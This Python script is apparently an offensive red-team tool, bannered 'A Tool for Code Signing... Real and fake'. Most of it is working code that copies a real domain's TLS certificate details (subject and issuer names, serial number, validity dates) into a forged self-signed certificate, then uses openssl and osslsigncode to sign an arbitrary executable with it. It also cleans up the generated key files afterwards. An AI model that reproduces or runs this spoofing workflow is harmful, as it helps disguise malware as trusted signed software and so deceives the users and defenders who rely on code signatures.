#!/usr/bin/env python3

import argparse
import os
import random
import shutil
import socket
import ssl
import string
import subprocess
import sys

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import ExtendedKeyUsageOID, NameOID

LETTERS = string.ascii_letters + string.digits


def rand_string(n):
    return "".join(random.choices(LETTERS, k=n))


def var_number_length(min_len, max_len):
    return rand_string(random.randint(min_len, max_len))


def get_certificate(domain):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with socket.create_connection((domain, 443)) as sock:
        with ctx.wrap_socket(sock, server_hostname=domain) as s:
            der = s.getpeercert(binary_form=True)
    return x509.load_der_x509_certificate(der)


def _get_cn(name):
    attrs = name.get_attributes_for_oid(NameOID.COMMON_NAME)
    return attrs[0].value if attrs else ""


def generate_cert(domain, input_file):
    try:
        real_cert = get_certificate(domain)
    except Exception:
        folder = os.path.splitext(input_file)[0]
        if os.path.isdir(folder):
            shutil.rmtree(folder)
        sys.exit(
            f"Error: The domain: {domain} does not exist or is not accessible from the host you are compiling on"
        )

    private_key = rsa.generate_private_key(public_exponent=65537, key_size=4096)

    with open(domain + ".key", "wb") as f:
        f.write(
            private_key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.PKCS8,
                encryption_algorithm=serialization.NoEncryption(),
            )
        )

    subject = x509.Name(
        [x509.NameAttribute(NameOID.COMMON_NAME, _get_cn(real_cert.subject))]
    )
    issuer = x509.Name(
        [x509.NameAttribute(NameOID.COMMON_NAME, _get_cn(real_cert.issuer))]
    )

    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(private_key.public_key())
        .serial_number(real_cert.serial_number)
        .not_valid_before(real_cert.not_valid_before_utc)
        .not_valid_after(real_cert.not_valid_after_utc)
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .add_extension(
            x509.KeyUsage(
                digital_signature=True,
                content_commitment=False,
                key_encipherment=False,
                data_encipherment=False,
                key_agreement=False,
                key_cert_sign=True,
                crl_sign=False,
                encipher_only=False,
                decipher_only=False,
            ),
            critical=True,
        )
        .add_extension(
            x509.ExtendedKeyUsage(
                [ExtendedKeyUsageOID.SERVER_AUTH, ExtendedKeyUsageOID.CLIENT_AUTH]
            ),
            critical=False,
        )
        .sign(private_key, hashes.SHA256())
    )

    with open(domain + ".pem", "wb") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))


def generate_pfx(password, domain):
    cmd = [
        "openssl",
        "pkcs12",
        "-export",
        "-out",
        domain + ".pfx",
        "-inkey",
        domain + ".key",
        "-in",
        domain + ".pem",
        "-passin",
        "pass:" + password,
        "-passout",
        "pass:" + password,
    ]
    result = subprocess.run(cmd)
    if result.returncode != 0:
        sys.exit(f"openssl pkcs12 failed with return code {result.returncode}")


def sign_executable(password, pfx, file_in, file_out):
    cmd = [
        "osslsigncode",
        "sign",
        "-pkcs12",
        pfx,
        "-in",
        file_in,
        "-out",
        file_out,
        "-pass",
        password,
    ]
    result = subprocess.run(cmd)
    if result.returncode != 0:
        sys.exit(f"osslsigncode sign failed with return code {result.returncode}")


def check(target):
    result = subprocess.run(["osslsigncode", "verify", target])
    if result.returncode != 0:
        sys.exit(f"osslsigncode verify failed with return code {result.returncode}")


def _remove(path, debug_fn):
    debug_fn(f"[!] Deleting {path}")
    try:
        os.remove(path)
    except FileNotFoundError:
        pass


def main():
    print(r"""
    .____    .__               .____    .__       .__     __
    |    |   |__| _____   ____ |    |   |__| ____ |  |___/  |_  ___________
    |    |   |  |/     \_/ __ \|    |   |  |/ ___\|  |  \   __\/ __ \_  __ \
    |    |___|  |  Y Y  \  ___/|    |___|  / /_/  >   Y  \  | \  ___/|  | \/
    |_______ \__|__|_|  /\___  >_______ \__\___  /|___|  /__|  \___  >__|
            \/        \/     \/        \/ /_____/      \/          \/
                                @Tyl0us


[*] A Tool for Code Signing... Real and fake""")

    parser = argparse.ArgumentParser()
    parser.add_argument("-O", dest="out_file", default="", help="Signed file name")
    parser.add_argument(
        "-I", dest="input_file", default="", help="Unsigned file name to be signed"
    )
    parser.add_argument(
        "-Domain",
        dest="domain",
        default="",
        help="Domain you want to create a fake code sign for",
    )
    parser.add_argument(
        "-Password", dest="password", default="", help="Password for real certificate"
    )
    parser.add_argument(
        "-Real", dest="real", default="", help="Path to a valid .pfx certificate file"
    )
    parser.add_argument(
        "-Verify",
        dest="verify",
        default="",
        help="Verifies a file's code sign certificate",
    )
    parser.add_argument("-debug", action="store_true", help="Print debug statements")
    args = parser.parse_args()

    def debug(msg):
        if args.debug:
            print(f"[DEBUG] {msg}")

    if not args.verify and not args.input_file and not args.out_file:
        sys.exit("Error: Please provide a file to sign or a file check")
    if not args.verify and not args.input_file:
        sys.exit("Error: Please provide a file to sign")
    if not args.verify and not args.out_file:
        sys.exit("Error: Please provide a name for the signed file")
    if not args.real and not args.domain and not args.verify:
        sys.exit(
            "Error: Please specify a valid path to a .pfx file or specify the domain to spoof"
        )

    if args.verify:
        print(f"[*] Checking code signed on file: {args.verify}")
        check(args.verify)
        sys.exit(3)

    if args.real:
        print(f"[*] Signing {args.input_file} with a valid cert {args.real}")
        sign_executable(args.password, args.real, args.input_file, args.out_file)
    else:
        password = var_number_length(8, 12)
        pfx = args.domain + ".pfx"
        print(f"[*] Signing {args.input_file} with a fake cert")
        generate_cert(args.domain, args.input_file)
        generate_pfx(password, args.domain)
        sign_executable(password, pfx, args.input_file, args.out_file)

    print("[*] Cleaning up....")
    if args.domain:
        _remove(args.domain + ".pem", debug)
        _remove(args.domain + ".key", debug)
        _remove(args.domain + ".pfx", debug)

    print("\033[32m[+]\033[0m Signed File Created.")


if __name__ == "__main__":
    main()
